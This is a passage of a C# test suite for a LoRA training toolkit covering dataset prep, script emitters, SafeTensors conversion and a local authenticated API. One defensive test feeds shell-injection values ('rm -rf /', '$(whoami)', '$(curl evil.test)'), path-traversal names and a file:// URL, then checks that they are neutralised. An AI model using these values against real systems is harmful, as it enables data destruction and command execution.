        // 1. Frame rate rational parser & keyframe consensus merger.
        Assert(Math.Abs(VideoDatasetEngine.ParseFrameRate("30000/1001") - 29.97002997) < 0.001, "NTSC frame rate parse failed");
        Assert(Math.Abs(VideoDatasetEngine.ParseFrameRate("16/1") - 16.0) < 0.001, "Integer rational fps parse failed");

        string merged = VideoDatasetEngine.MergeKeyframeCaptions(
            [
                "1girl, long hair, standing, outdoor",
                "1girl, long hair, running, dynamic pose",
                "1girl, long hair, smile, outdoor"
            ],
            "motion_tok",
            maxTags: 10);
        Assert(merged.StartsWith("motion_tok, 1girl, long hair", StringComparison.Ordinal),
            $"Expected trigger + 3-vote consensus tags first, got: {merged}");
        Assert(merged.Contains("outdoor") && merged.Contains("dynamic pose"),
            $"Expected secondary tags retained, got: {merged}");

        // 2. Header-only video scan + duplicate detection + dry-run/non-transcode staging (works without ffprobe/ffmpeg in CI).
        string vSrc = Path.Combine(root, "vid_src");
        string vDst = Path.Combine(root, "vid_dst");
        Directory.CreateDirectory(vSrc);

        byte[] gifPayload = "GIF89a\x00\x02\x00\x02\x80\x00\x00\x00\x00\x00\xFF\xFF\xFF\x2C\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02\x44\x01\x00\x3B"u8.ToArray(); // 512x512 GIF
        File.WriteAllBytes(Path.Combine(vSrc, "clip_01.gif"), gifPayload);
        File.WriteAllText(Path.Combine(vSrc, "clip_01.txt"), "1girl, dancing, cinematic lighting");
        File.WriteAllBytes(Path.Combine(vSrc, "clip_02_dup.gif"), gifPayload);
        File.WriteAllBytes(Path.Combine(vSrc, "clip_03_static_ignored.png"), MakeFakePng(512, 512, 3));

        var report = await VideoDatasetEngine.ScanAsync(vSrc, new VideoScanOptions
        {
            MinShortSide = 320,
            UseFfprobe = false,
            ComputeContentHashes = true
        });
        Assert(report.TotalClips == 2, $"Expected 2 video/GIF clips (static PNG ignored), got {report.TotalClips}");
        Assert(report.CleanClipCount == 1, $"Expected 1 clean clip, got {report.CleanClipCount}");
        Assert(report.DuplicateCount == 1, $"Expected 1 duplicate clip, got {report.DuplicateCount}");
        Assert(report.ClipsWithCaptions == 1, $"Expected 1 captioned clip, got {report.ClipsWithCaptions}");

        var prep = await VideoDatasetEngine.PrepareAsync(report, new VideoPrepOptions
        {
            SourceDirectory = vSrc,
            OutputDirectory = vDst,
            TriggerWord = "motion_tok",
            TargetWidth = 832,
            TargetHeight = 480,
            TargetFps = 16,
            TargetFrameCount = 49,
            TranscodeWithFfmpeg = false
        });
        Assert(prep.ExportedClips == 1 && prep.SkippedClips == 1, $"Unexpected prep counts: exp={prep.ExportedClips}, skip={prep.SkippedClips}");
        Assert(File.Exists(prep.ManifestPath) && File.Exists(prep.MusubiTomlPath), "Missing video metadata.jsonl or dataset_video.toml");
        string capWritten = File.ReadAllText(Path.Combine(prep.OutputVideoDirectory, "000001_clip_01.txt"));
        Assert(capWritten.StartsWith("motion_tok, 1girl, dancing", StringComparison.Ordinal), $"Video caption trigger mismatch: {capWritten}");
    }

    private static void TestVideoEmittersAndSafeTensors(string root)
    {
        // 1. Wan 2.1 CUDA (musubi-tuner) + Wan 2.2 TPU + LTX-2 CUDA/TPU emitters.
        var wanCuda = TrainingConfigEmitter.BuildPlan(
            TrainingConfigEmitter.CreateDefaultProfile(BaseModelArch.Wan21, ComputeTarget.CudaSdScripts, "wan_vid", "wan_tok"));
        Assert(wanCuda.EmittedFiles.ContainsKey("dataset_video.toml"), "Wan CUDA missing dataset_video.toml");
        Assert(wanCuda.EmittedFiles.ContainsKey("train_video_lora.sh"), "Wan CUDA missing train_video_lora.sh");
        Assert(wanCuda.EmittedFiles.ContainsKey("auto_caption_video.py"), "Wan CUDA missing auto_caption_video.py");
        Assert(wanCuda.EmittedFiles["train_video_lora.sh"].Contains("networks.lora_wan"), "Wan CUDA must target networks.lora_wan");
        Assert(wanCuda.EmittedFiles["wan_vid.json"].Contains("Wan 2.1"), "Wan sidecar missing Wan 2.1 baseModel");

        var ltxTpu = TrainingConfigEmitter.BuildPlan(
            TrainingConfigEmitter.CreateDefaultProfile(BaseModelArch.Ltx2, ComputeTarget.CloudTpuXla, "ltx_vid", "ltx_tok") with
            {
                TpuAcceleratorType = "v6e-4",
                VideoFps = 24,
                VideoFrameCount = 49
            });
        Assert(ltxTpu.EmittedFiles.ContainsKey("train_video_lora_tpu.py"), "LTX TPU missing train_video_lora_tpu.py");
        Assert(ltxTpu.EmittedFiles["train_video_lora_tpu.py"].Contains("LTXVideoTransformer3DModel"), "LTX TPU must use LTXVideoTransformer3DModel");
        Assert(ltxTpu.EmittedFiles["train_video_lora_tpu.py"].Contains("export_haven_lora_safetensors"), "LTX TPU must export Haven-native SafeTensors");
        Assert(ltxTpu.EmittedFiles["ltx_vid.json"].Contains("LTX-2"), "LTX sidecar missing LTX-2 baseModel");

        // 2. SafeTensors inspector & converter support for Wan PEFT adapters -> diffusion_model.*.lora_down/up + .alpha.
        string wanIn = Path.Combine(root, "peft_wan.safetensors");
        string wanOut = Path.Combine(root, "haven_wan.safetensors");
        string wanHdr = """{"__metadata__":{"modelspec.architecture":"wan-2.1-t2v","ss_network_dim":"16","ss_network_alpha":"16"},"base_model.model.blocks.0.self_attn.q.lora_A.weight":{"dtype":"F16","shape":[16,1536],"data_offsets":[0,64]},"base_model.model.blocks.0.self_attn.q.lora_B.weight":{"dtype":"F16","shape":[1536,16],"data_offsets":[64,128]}}""";
        WriteMockSafeTensors(wanIn, wanHdr, 128);

        var inspectedWan = SafeTensorsInspector.Inspect(wanIn);
        Assert(inspectedWan.DetectedArchitecture == "wan21", $"Expected wan21 arch, got '{inspectedWan.DetectedArchitecture}'");

        var conv = SafeTensorsConverter.ConvertToHaven(new SafeTensorsConversionOptions
        {
            InputPath = wanIn,
            OutputPath = wanOut,
            TriggerWord = "wan_tok",
            WriteHavenSidecar = true
        });
        Assert(conv.TargetArchitecture == "wan21" && conv.InjectedAlphaScalars == 1, $"Unexpected Wan conversion result: arch={conv.TargetArchitecture}, alpha={conv.InjectedAlphaScalars}");
        var afterWan = SafeTensorsInspector.Inspect(wanOut);
        Assert(afterWan.CompatibilityWarnings.Count == 0 && afterWan.DetectedArchitecture == "wan21",
            $"Converted Wan LoRA still had warnings: {string.Join("; ", afterWan.CompatibilityWarnings)}");
    }

    private static void TestLocalCpuBaselineEmitters(string root)
    {
        foreach (BaseModelArch arch in Enum.GetValues<BaseModelArch>())
        {
            var prof = TrainingConfigEmitter.CreateDefaultProfile(arch, ComputeTarget.LocalCpu, $"cpu_{arch}", "cpu_tok");
            var plan = TrainingConfigEmitter.BuildPlan(prof);
            bool isVid = TrainingConfigEmitter.IsVideoArchitecture(arch);
            string pyKey = isVid ? "train_video_lora_cpu.py" : "train_lora_cpu.py";

            Assert(plan.EmittedFiles.ContainsKey(pyKey), $"LocalCpu {arch} missing {pyKey}");
            Assert(plan.EmittedFiles.ContainsKey("run_cpu.ps1") && plan.EmittedFiles.ContainsKey("run_cpu.sh"),
                $"LocalCpu {arch} missing run_cpu launchers");
            Assert(plan.EmittedFiles[pyKey].Contains("export_haven_lora_safetensors"),
                $"LocalCpu {arch} must export Haven-native SafeTensors");
            Assert(!plan.EmittedFiles[pyKey].Contains("converted[stem + \".alpha\"] = alpha_scalar"),
                $"LocalCpu {arch} must allocate an independent .alpha tensor per layer to avoid SafeTensors shared-memory errors");
            Assert(plan.EmittedFiles[pyKey].Contains("--save-every-steps") && plan.EmittedFiles[pyKey].Contains("--resume") && plan.EmittedFiles[pyKey].Contains("--stop-file"),
                $"LocalCpu {arch} must support step-based checkpointing, auto-resume, and graceful stop-file");
            Assert(plan.EmittedFiles[pyKey].Contains("atomic_torch_save") && plan.EmittedFiles[pyKey].Contains("fmt_eta"),
                $"LocalCpu {arch} must use atomic .pt writes and formatted ETA telemetry");
            Assert(plan.EmittedFiles[pyKey].Contains("torch.amp.autocast(\"cpu\""),
                $"LocalCpu {arch} must use CPU bf16 autocast");
            if (!isVid)
            {
                Assert(plan.EmittedFiles[pyKey].Contains("load_index_duplicate_set") && plan.EmittedFiles[pyKey].Contains("resolve_cache_batch_size"),
                    $"LocalCpu {arch} should skip .loraforge-index.json exact dupes and auto-size Phase 1 cache batches");
                Assert(plan.EmittedFiles[pyKey].Contains("compute_diffusion_loss") && plan.EmittedFiles[pyKey].Contains("resolve_aspect_bucket") && plan.EmittedFiles[pyKey].Contains("resolve_compute_device"),
                    $"LocalCpu {arch} should include Min-SNR-gamma/v-pred loss, aspect bucketing, and unified device selection");
                Assert(plan.EmittedFiles[pyKey].Contains("--caption-dropout") && plan.EmittedFiles[pyKey].Contains("--noise-offset") && plan.EmittedFiles[pyKey].Contains("ema="),
                    $"LocalCpu {arch} should include CFG caption dropout, noise offset, and EMA loss telemetry");
                Assert(plan.EmittedFiles[pyKey].Contains("torch.inference_mode()") && plan.EmittedFiles[pyKey].Contains("safe_vae_encode") && plan.EmittedFiles[pyKey].Contains(".contiguous().clone()"),
                    $"LocalCpu {arch} should use inference_mode, OOM-safe VAE slicing, and cloned tensor slices to prevent .pt storage bloat");
            }
            if (!isVid && arch != BaseModelArch.Flux1)
            {
                Assert(plan.EmittedFiles[pyKey].Contains("from_single_file"),
                    $"LocalCpu {arch} should support local .safetensors checkpoints via from_single_file");
                Assert(plan.EmittedFiles[pyKey].Contains("resolve_cpu_precision") && plan.EmittedFiles[pyKey].Contains("channels_last"),
                    $"LocalCpu {arch} should include ISA-aware precision and channels_last CPU tuning");
            }
        }

        string profPath = Path.Combine(root, "cpu_profile.loraforge.json");
        var saved = new LoraForgeProjectFile
        {
            DatasetDirectory = root,
            Training = TrainingConfigEmitter.CreateDefaultProfile(BaseModelArch.Sdxl, ComputeTarget.LocalCpu, "cpu_xl", "xl_tok")
        };
        ProjectProfileStore.Save(profPath, saved);
        var loaded = ProjectProfileStore.Load(profPath);
        Assert(loaded.Training.Backend == ComputeTarget.LocalCpu, "Expected LocalCpu backend roundtrip");
    }

    private static void TestLicenseAndSecurityHardening(string root)
    {
        // 1. Assembly PE copyright / company / SPDX metadata stamped via Directory.Build.props.
        var coreAsm = typeof(TrainingConfigEmitter).Assembly;
        string? company = coreAsm.GetCustomAttribute<AssemblyCompanyAttribute>()?.Company;
        string? copyright = coreAsm.GetCustomAttribute<AssemblyCopyrightAttribute>()?.Copyright;
        string? spdx = coreAsm.GetCustomAttributes<AssemblyMetadataAttribute>()
            .FirstOrDefault(a => a.Key == "SPDX-License-Identifier")?.Value;
        Assert(company == "Barrer Software", $"Expected Company='Barrer Software', got '{company}'");
        Assert(copyright is not null && copyright.Contains("Daniel Elliott / Barrer Software", StringComparison.Ordinal),
            $"Missing Barrer Software copyright attribute: '{copyright}'");
        Assert(spdx == "AGPL-3.0-only OR LicenseRef-LoraForge-Commercial", $"Unexpected SPDX attribute: '{spdx}'");

        // 2. Shell & Python injection neutralization in emitted CUDA / Cloud TPU / Local CPU bundles.
        var hostileProfile = TrainingConfigEmitter.CreateDefaultProfile(BaseModelArch.Sd15, ComputeTarget.CloudTpuXla, "evil;rm -rf /", "tok'$(id)`uname`\"") with
        {
            BaseModelId = "org/model\"; $(whoami) `id`",
            GcpProjectId = "my-proj; rm -rf /",
            GcpZone = "us-central1-a$(evil)",
            TpuAcceleratorType = "v6e-4`evil`",
            GcsBucketUri = "gs://my-bucket/$(curl evil.test)",
            MixedPrecision = "bf16; evil"
        };
        var tpuPlan = TrainingConfigEmitter.BuildPlan(hostileProfile);
        string provSh = tpuPlan.EmittedFiles["provision_tpu.sh"];
        Assert(provSh.Contains("SPDX-License-Identifier: AGPL-3.0-only OR LicenseRef-LoraForge-Commercial"), "Missing SPDX header in provision_tpu.sh");
        Assert(!provSh.Contains("rm -rf /") && !provSh.Contains("$(evil)") && !provSh.Contains("$(curl"),
            "Shell metacharacters were not stripped from GCP/GCS fields in provision_tpu.sh");
        Assert(!provSh.Contains("--trigger 'tok'$(id)"), "Unescaped single-quote/subshell in remote --trigger");
        Assert(tpuPlan.EmittedFiles["train_lora_tpu.py"].Contains("SPDX-License-Identifier"), "Missing SPDX header in train_lora_tpu.py");

        var cudaPlan = TrainingConfigEmitter.BuildPlan(hostileProfile with { Backend = ComputeTarget.CudaSdScripts });
        string cudaSh = cudaPlan.EmittedFiles["train_lora.sh"];
        Assert(cudaSh.Contains("SPDX-License-Identifier"), "Missing SPDX header in train_lora.sh");
        Assert(cudaSh.Contains("\\$(whoami)") && cudaSh.Contains("\\`id\\`"), "Expected escaped $() and backticks in CUDA bash script");
        Assert(cudaSh.Contains("--mixed_precision=\"bf16\""), "Expected mixed_precision whitelisted to bf16");

        var cpuPlan = TrainingConfigEmitter.BuildPlan(hostileProfile with { Backend = ComputeTarget.LocalCpu });
        Assert(cpuPlan.EmittedFiles["train_lora_cpu.py"].Contains("SPDX-License-Identifier") &&
               cpuPlan.EmittedFiles["run_cpu.ps1"].Contains("SPDX-License-Identifier") &&
               cpuPlan.EmittedFiles["run_cpu.sh"].Contains("SPDX-License-Identifier"),
            "Missing SPDX header in Local CPU bundle scripts");
        Assert(Wd14Tagger.EmitWorkerScript().Contains("SPDX-License-Identifier"), "Missing SPDX header in WD14 worker script");

        // 3. Path traversal rejection in WritePlanToDirectory (both POSIX '/' and Windows '\' separators).
        foreach (string badName in new[] { "../escaped.txt", "..\\escaped.txt" })
        {
            var traversalPlan = new TrainingPlan
            {
                EffectiveBatchSize = 1,
                StepsPerEpoch = 1,
                TotalSteps = 1,
                EstimatedVramGb = 1,
                EmittedFiles = new Dictionary<string, string> { [badName] = "nope" }
            };
            bool blockedTraversal = false;
            try
            {
                TrainingConfigEmitter.WritePlanToDirectory(traversalPlan, Path.Combine(root, "safe_out"));
            }
            catch (InvalidOperationException)
            {
                blockedTraversal = true;
            }
            Assert(blockedTraversal, $"WritePlanToDirectory must block relative '..' path traversal ('{badName}')");
        }

        // 4. SafeTensorsConverter rejects duplicate output key collision and negative shapes.
        string dupSt = Path.Combine(root, "dup_collision.safetensors");
        string dupHeader = """{"base_model.model.unet.mid.lora_A.weight":{"dtype":"F16","shape":[4,4],"data_offsets":[0,32]},"unet.mid.lora_down.weight":{"dtype":"F16","shape":[4,4],"data_offsets":[32,64]}}""";
        WriteMockSafeTensors(dupSt, dupHeader, 64);
        bool blockedDup = false;
        try
        {
            SafeTensorsConverter.ConvertToHaven(new SafeTensorsConversionOptions
            {
                InputPath = dupSt,
                OutputPath = Path.Combine(root, "dup_out.safetensors"),
                WriteHavenSidecar = false
            });
        }
        catch (InvalidDataException)
        {
            blockedDup = true;
        }
        Assert(blockedDup, "SafeTensorsConverter must reject duplicate rewritten output tensor keys");

        string negSt = Path.Combine(root, "neg_shape.safetensors");
        string negHeader = """{"unet.mid.lora_down.weight":{"dtype":"F16","shape":[-4,4],"data_offsets":[0,32]}}""";
        WriteMockSafeTensors(negSt, negHeader, 32);
        bool blockedNeg = false;
        try
        {
            SafeTensorsConverter.ConvertToHaven(new SafeTensorsConversionOptions
            {
                InputPath = negSt,
                OutputPath = Path.Combine(root, "neg_out.safetensors"),
                WriteHavenSidecar = false
            });
        }
        catch (InvalidDataException)
        {
            blockedNeg = true;
        }
        Assert(blockedNeg, "SafeTensorsConverter must reject negative tensor dimensions");

        // 5. HTTP scheme validation blocks non-HTTP schemes (e.g. file://).
        bool blockedScheme = false;
        try
        {
            HavenBridgeClient.ValidateHttpBaseUrl("file:///C:/Windows/win.ini");
        }
        catch (ArgumentException)
        {
            blockedScheme = true;
        }
        Assert(blockedScheme, "ValidateHttpBaseUrl must reject non-http(s) URI schemes");
        Assert(HavenBridgeClient.ValidateHttpBaseUrl("http://127.0.0.1:1234/") == "http://127.0.0.1:1234",
            "ValidateHttpBaseUrl should normalize valid http URLs");
    }

    private static int GetFreeLoopbackPort()
    {
        using var sock = new TcpListener(IPAddress.Loopback, 0);
        sock.Start();
        int port = ((IPEndPoint)sock.LocalEndpoint).Port;
        sock.Stop();
        return port;
    }

    private static async Task TestApiServerRestAuthAndSseAsync(string root)
    {
        // 1. Non-loopback bind without API key must be refused unless explicitly opted in.
        bool refusedRemote = false;
        try
        {
            using var badSrv = new LoraForgeApiServer(new LoraForgeApiServerOptions { Host = "0.0.0.0", Port = 19999 });
        }
        catch (InvalidOperationException)
        {
            refusedRemote = true;
        }
        Assert(refusedRemote, "API server must refuse non-loopback bind without --api-key");

        // 2. Prepare small test dataset + mock PEFT SafeTensors for live HTTP API testing.
        string dsDir = Path.Combine(root, "api_ds");
        string prepOut = Path.Combine(root, "api_prep_out");
        Directory.CreateDirectory(dsDir);
        File.WriteAllBytes(Path.Combine(dsDir, "hero.png"), MakeFakePng(512, 512, 77));
        File.WriteAllText(Path.Combine(dsDir, "hero.txt"), "api_tok, 1girl, solo, studio lighting");

        string peftIn = Path.Combine(root, "api_peft.safetensors");
        string havenOut = Path.Combine(root, "api_haven.safetensors");
        string peftHeader = """{"base_model.model.unet.down_blocks.0.attentions.0.transformer_blocks.0.attn2.to_k.lora_A.weight":{"dtype":"F16","shape":[8,768],"data_offsets":[0,12288]},"base_model.model.unet.down_blocks.0.attentions.0.transformer_blocks.0.attn2.to_k.lora_B.weight":{"dtype":"F16","shape":[320,8],"data_offsets":[12288,17408]}}""";
        WriteMockSafeTensors(peftIn, peftHeader, 17408);

        int port = GetFreeLoopbackPort();
        const string secret = "test-barrer-secret-key-99";
        using var server = new LoraForgeApiServer(new LoraForgeApiServerOptions
        {
            Host = "127.0.0.1",
            Port = port,
            ApiKey = secret
        });
        server.Start();

        try
        {
            using var http = new HttpClient { BaseAddress = new Uri(server.BaseUrl), Timeout = TimeSpan.FromSeconds(15) };

            // 3. Public health & AGPLv3 Section 13 license endpoints require no auth.
            var healthResp = await http.GetAsync("/api/health");
            Assert(healthResp.StatusCode == HttpStatusCode.OK, $"Expected 200 /api/health, got {healthResp.StatusCode}");
            string healthBody = await healthResp.Content.ReadAsStringAsync();
            Assert(healthBody.Contains("Barrer Software") && healthBody.Contains("https://github.com/ssfdre38/lora-forge"),
                "Health endpoint must expose copyright and source_url");

            var licResp = await http.GetAsync("/api/license");
            Assert(licResp.StatusCode == HttpStatusCode.OK, $"Expected 200 /api/license, got {licResp.StatusCode}");
            string licBody = await licResp.Content.ReadAsStringAsync();
            Assert(licBody.Contains("AGPL-3.0-only") && licBody.Contains("100% to the user"), "Unexpected /api/license body");

            // 4. Protected routes return 401 without valid Bearer token.
            var unauthResp = await http.PostAsync("/api/scan", new StringContent(JsonSerializer.Serialize(new { directory = dsDir }), Encoding.UTF8, "application/json"));
            Assert(unauthResp.StatusCode == HttpStatusCode.Unauthorized, $"Expected 401 without Bearer token, got {unauthResp.StatusCode}");

            http.DefaultRequestHeaders.Authorization = new AuthenticationHeaderValue("Bearer", secret);

            // 5. Synchronous endpoints: /api/scan, /api/tags/analyze, /api/emit, /api/convert, /api/inspect
            var scanResp = await http.PostAsync("/api/scan", new StringContent(JsonSerializer.Serialize(new { directory = dsDir, resolution = 512 }), Encoding.UTF8, "application/json"));
            Assert(scanResp.StatusCode == HttpStatusCode.OK, $"Scan failed: {scanResp.StatusCode}");
            using (var scanDoc = JsonDocument.Parse(await scanResp.Content.ReadAsStringAsync()))
            {
                Assert(scanDoc.RootElement.GetProperty("curated_clean_count").GetInt32() == 1, "Expected 1 clean image from /api/scan");
            }

            var tagsResp = await http.PostAsync("/api/tags/analyze", new StringContent(JsonSerializer.Serialize(new { directory = dsDir }), Encoding.UTF8, "application/json"));
            Assert(tagsResp.StatusCode == HttpStatusCode.OK, $"Tags analyze failed: {tagsResp.StatusCode}");
            Assert((await tagsResp.Content.ReadAsStringAsync()).Contains("api_tok"), "Expected api_tok in /api/tags/analyze");

            var emitResp = await http.PostAsync("/api/emit", new StringContent(JsonSerializer.Serialize(new { arch = "sd15", backend = "cpu", name = "api_lora", trigger = "api_tok" }), Encoding.UTF8, "application/json"));
            Assert(emitResp.StatusCode == HttpStatusCode.OK, $"Emit failed: {emitResp.StatusCode}");
            Assert((await emitResp.Content.ReadAsStringAsync()).Contains("train_lora_cpu.py"), "Expected train_lora_cpu.py from /api/emit");

            var convResp = await http.PostAsync("/api/convert", new StringContent(JsonSerializer.Serialize(new { input_path = peftIn, output_path = havenOut, trigger = "api_tok" }), Encoding.UTF8, "application/json"));
            Assert(convResp.StatusCode == HttpStatusCode.OK && File.Exists(havenOut), $"Convert failed: {convResp.StatusCode}");

            var inspResp = await http.PostAsync("/api/inspect", new StringContent(JsonSerializer.Serialize(new { path = havenOut }), Encoding.UTF8, "application/json"));
            Assert(inspResp.StatusCode == HttpStatusCode.OK, $"Inspect failed: {inspResp.StatusCode}");
            Assert((await inspResp.Content.ReadAsStringAsync()).Contains("\"detected_architecture\": \"sd15\""), "Expected sd15 from /api/inspect");

            // 6. Async background job (/api/jobs/prep) + real-time SSE stream (/api/jobs/{id}/events)
            var prepReq = JsonSerializer.Serialize(new
            {
                source_directory = dsDir,
                output_directory = prepOut,
                trigger = "api_tok",
                repeats = 2,
                hardlink = false
            });
            var jobResp = await http.PostAsync("/api/jobs/prep", new StringContent(prepReq, Encoding.UTF8, "application/json"));
            Assert(jobResp.StatusCode == HttpStatusCode.Accepted, $"Expected 202 Accepted for /api/jobs/prep, got {jobResp.StatusCode}");
            string jobId;
            string eventsUrl;
            using (var jobDoc = JsonDocument.Parse(await jobResp.Content.ReadAsStringAsync()))
            {
                jobId = jobDoc.RootElement.GetProperty("job_id").GetString()!;
                eventsUrl = jobDoc.RootElement.GetProperty("events_url").GetString()!;
            }

            string sseText = await http.GetStringAsync(eventsUrl);
            Assert(sseText.Contains("event: log") && sseText.Contains("event: done") && sseText.Contains("completed"),
                $"Expected log + done SSE events, got: {sseText}");

            var statusResp = await http.GetAsync($"/api/jobs/{jobId}");
            Assert(statusResp.StatusCode == HttpStatusCode.OK, $"Expected 200 on job status, got {statusResp.StatusCode}");
            using (var stDoc = JsonDocument.Parse(await statusResp.Content.ReadAsStringAsync()))
            {
                Assert(stDoc.RootElement.GetProperty("status").GetString() == "completed", "Expected completed prep job status");
            }
        }
        finally
        {
            await server.StopAsync();
        }
    }

    private static void TestCheckpointSamplingAndV02Metadata()
    {
        Version? ver = typeof(TrainingConfigEmitter).Assembly.GetName().Version;
        Assert(ver is not null && ver.Major == 0 && ver.Minor >= 2, $"Expected v0.2+, got {ver}");

        foreach (BaseModelArch arch in new[] { BaseModelArch.Sd15, BaseModelArch.Sdxl, BaseModelArch.PonyXl })
        {
            var profile = TrainingConfigEmitter.CreateDefaultProfile(arch, ComputeTarget.LocalCpu, $"sample_{arch}", "sample_tok");
            var plan = TrainingConfigEmitter.BuildPlan(profile);
            string py = plan.EmittedFiles["train_lora_cpu.py"];
            string ps1 = plan.EmittedFiles["run_cpu.ps1"];

            Assert(py.Contains("def generate_checkpoint_sample("), $"Missing generate_checkpoint_sample in {arch}");
            Assert(py.Contains("--sample-prompt") && py.Contains("--sample-steps") && py.Contains("--sample-seed"),
                $"Missing sample CLI flags in {arch} train_lora_cpu.py");
            Assert(py.Contains("DPMSolverMultistepScheduler") && py.Contains("Sample preview"),
                $"Missing DPMSolverMultistepScheduler or Sample preview log in {arch}");
            Assert(ps1.Contains("$SamplePrompt") && ps1.Contains("--sample-prompt"),
                $"Missing -SamplePrompt forwarding in {arch} run_cpu.ps1");
        }
    }

    private static async Task TestEmbeddedWebUiAndHeadlessEndpointsAsync(string root)
    {
        Version? ver = typeof(LoraForgeApiServer).Assembly.GetName().Version;
        Assert(ver is not null && ver.Major == 0 && ver.Minor >= 3, $"Expected v0.3+, got {ver}");

        int port = GetFreeLoopbackPort();
        const string secret = "webui-test-token-03";
        using var server = new LoraForgeApiServer(new LoraForgeApiServerOptions
        {
            Host = "127.0.0.1",
            Port = port,
            ApiKey = secret
        });
        server.Start();

        try
        {
            using var http = new HttpClient { BaseAddress = new Uri(server.BaseUrl), Timeout = TimeSpan.FromSeconds(15) };

            // 1. Embedded dark Web UI served publicly on GET / and /index.html with strict CSP headers
            var uiResp = await http.GetAsync("/");
            Assert(uiResp.StatusCode == HttpStatusCode.OK, $"Expected 200 GET /, got {uiResp.StatusCode}");
            Assert(uiResp.Content.Headers.ContentType?.MediaType == "text/html", "Expected text/html for GET /");
            Assert(uiResp.Headers.TryGetValues("X-Frame-Options", out var xfo) && xfo.Contains("DENY"), "Missing X-Frame-Options: DENY on Web UI");
            Assert(uiResp.Headers.TryGetValues("Content-Security-Policy", out var csp) && csp.Any(c => c.Contains("default-src 'self'")), "Missing strict CSP on Web UI");
            string html = await uiResp.Content.ReadAsStringAsync();
            Assert(html.Contains("LoRA Forge") && html.Contains("Headless Web Studio") && html.Contains("AGPLv3") && html.Contains("/api/jobs/train-cpu"),
                "Embedded Web UI HTML missing expected LoRA Forge workbench markers");

            // 1b. Public embedded SVG & ICO favicons
            var svgResp = await http.GetAsync("/favicon.svg");
            Assert(svgResp.StatusCode == HttpStatusCode.OK && svgResp.Content.Headers.ContentType?.MediaType == "image/svg+xml",
                $"Expected 200 image/svg+xml for /favicon.svg, got {svgResp.StatusCode}");
            Assert((await svgResp.Content.ReadAsStringAsync()).Contains("<svg"), "Expected valid SVG body from /favicon.svg");

            var icoResp = await http.GetAsync("/favicon.ico");
            Assert(icoResp.StatusCode == HttpStatusCode.OK && icoResp.Content.Headers.ContentType?.MediaType == "image/x-icon",
                $"Expected 200 image/x-icon for /favicon.ico, got {icoResp.StatusCode}");
            byte[] icoBytes = await icoResp.Content.ReadAsByteArrayAsync();
            Assert(icoBytes.Length > 22 && icoBytes[0] == 0 && icoBytes[1] == 0 && icoBytes[2] == 1 && icoBytes[3] == 0,
                "Expected valid multi-size ICO header from /favicon.ico");

            // 2. /api/health reports web_ui=true and auth_required=true
            using (var hDoc = JsonDocument.Parse(await http.GetStringAsync("/api/health")))
            {
                Assert(hDoc.RootElement.GetProperty("web_ui").GetBoolean(), "Expected web_ui=true in /api/health");
                Assert(hDoc.RootElement.GetProperty("auth_required").GetBoolean(), "Expected auth_required=true in /api/health");
            }

            // 3. Auth still strictly enforced on /api/jobs and new headless endpoints
            var unauth = await http.GetAsync("/api/jobs");
            Assert(unauth.StatusCode == HttpStatusCode.Unauthorized, $"Expected 401 on /api/jobs without Bearer token, got {unauth.StatusCode}");

            http.DefaultRequestHeaders.Authorization = new AuthenticationHeaderValue("Bearer", secret);

            // 4. /api/haven/render validates required 'lora' field
            var badRender = await http.PostAsync("/api/haven/render", new StringContent("{}", Encoding.UTF8, "application/json"));
            Assert(badRender.StatusCode == HttpStatusCode.BadRequest, $"Expected 400 for missing lora on /api/haven/render, got {badRender.StatusCode}");

            // 5. /api/jobs/video-prep dry-run works end-to-end and /sample returns 404 when no sample image exists
            string vidDir = Path.Combine(root, "webui_vid_empty");
            string vidOut = Path.Combine(root, "webui_vid_out");
            Directory.CreateDirectory(vidDir);
            var vidJobResp = await http.PostAsync("/api/jobs/video-prep", new StringContent(JsonSerializer.Serialize(new
            {
                source_directory = vidDir,
                output_directory = vidOut,
                dry_run = true
            }), Encoding.UTF8, "application/json"));
            Assert(vidJobResp.StatusCode == HttpStatusCode.Accepted, $"Expected 202 for /api/jobs/video-prep, got {vidJobResp.StatusCode}");
            string vidJobId;
            using (var vDoc = JsonDocument.Parse(await vidJobResp.Content.ReadAsStringAsync()))
            {
                vidJobId = vDoc.RootElement.GetProperty("job_id").GetString()!;
                Assert(vDoc.RootElement.GetProperty("sample_url").GetString() == $"/api/jobs/{vidJobId}/sample", "Expected sample_url on job launch response");
            }

            string vidSse = await http.GetStringAsync($"/api/jobs/{vidJobId}/events");
            Assert(vidSse.Contains("event: done") && vidSse.Contains("completed"), $"Expected completed SSE for video-prep, got: {vidSse}");

            var sampleResp = await http.GetAsync($"/api/jobs/{vidJobId}/sample");
            Assert(sampleResp.StatusCode == HttpStatusCode.NotFound, $"Expected 404 when no sample exists, got {sampleResp.StatusCode}");
        }
        finally
        {
            await server.StopAsync();
        }
    }

    private static async Task TestServerConfigAndCustomBindAddressAsync(string root)
    {
        // 1. Assembly version bumped to 0.4+
        Version? ver = typeof(ServerConfigStore).Assembly.GetName().Version;
        Assert(ver is not null && ver.Major == 0 && ver.Minor >= 4, $"Expected v0.4+, got {ver}");

        // 2. CSPRNG API key generation & loopback host checks
        string key1 = ServerConfigStore.GenerateSecureApiKey();
        string key2 = ServerConfigStore.GenerateSecureApiKey();
        Assert(key1.Length >= 40 && key1 != key2, "GenerateSecureApiKey should return unique >=40 char URL-safe secrets");
        Assert(ServerConfigStore.IsLoopbackHost("127.0.0.1") && ServerConfigStore.IsLoopbackHost("localhost") && ServerConfigStore.IsLoopbackHost("::1"),
            "Expected loopback hosts to be recognized as loopback");
        Assert(!ServerConfigStore.IsLoopbackHost("0.0.0.0") && !ServerConfigStore.IsLoopbackHost("100.64.12.34") && !ServerConfigStore.IsLoopbackHost("192.168.1.50"),
            "Expected LAN/VPN/wildcard hosts to be classified as non-loopback");

        // 3. server.json atomic save & load round-trip
        string cfgPath = Path.Combine(root, "nested", "server.json");
        var saved = new LoraForgeServerConfig
        {
            Host = "100.64.12.34",
            Port = 8865,
            ApiKey = key1,
            AllowInsecureRemote = false
        };
        string writtenPath = ServerConfigStore.Save(saved, cfgPath);
        Assert(File.Exists(writtenPath), "Expected server.json to exist after Save");
        var loaded = ServerConfigStore.Load(cfgPath);
        Assert(loaded.Host == "100.64.12.34" && loaded.Port == 8865 && loaded.ApiKey == key1 && !loaded.AllowInsecureRemote,
            $"Unexpected server.json round-trip: {loaded}");

        // 4. Resolution precedence: CLI > environment > server.json > defaults
        string? origHost = Environment.GetEnvironmentVariable("LORAFORGE_HOST");
        string? origPort = Environment.GetEnvironmentVariable("LORAFORGE_PORT");
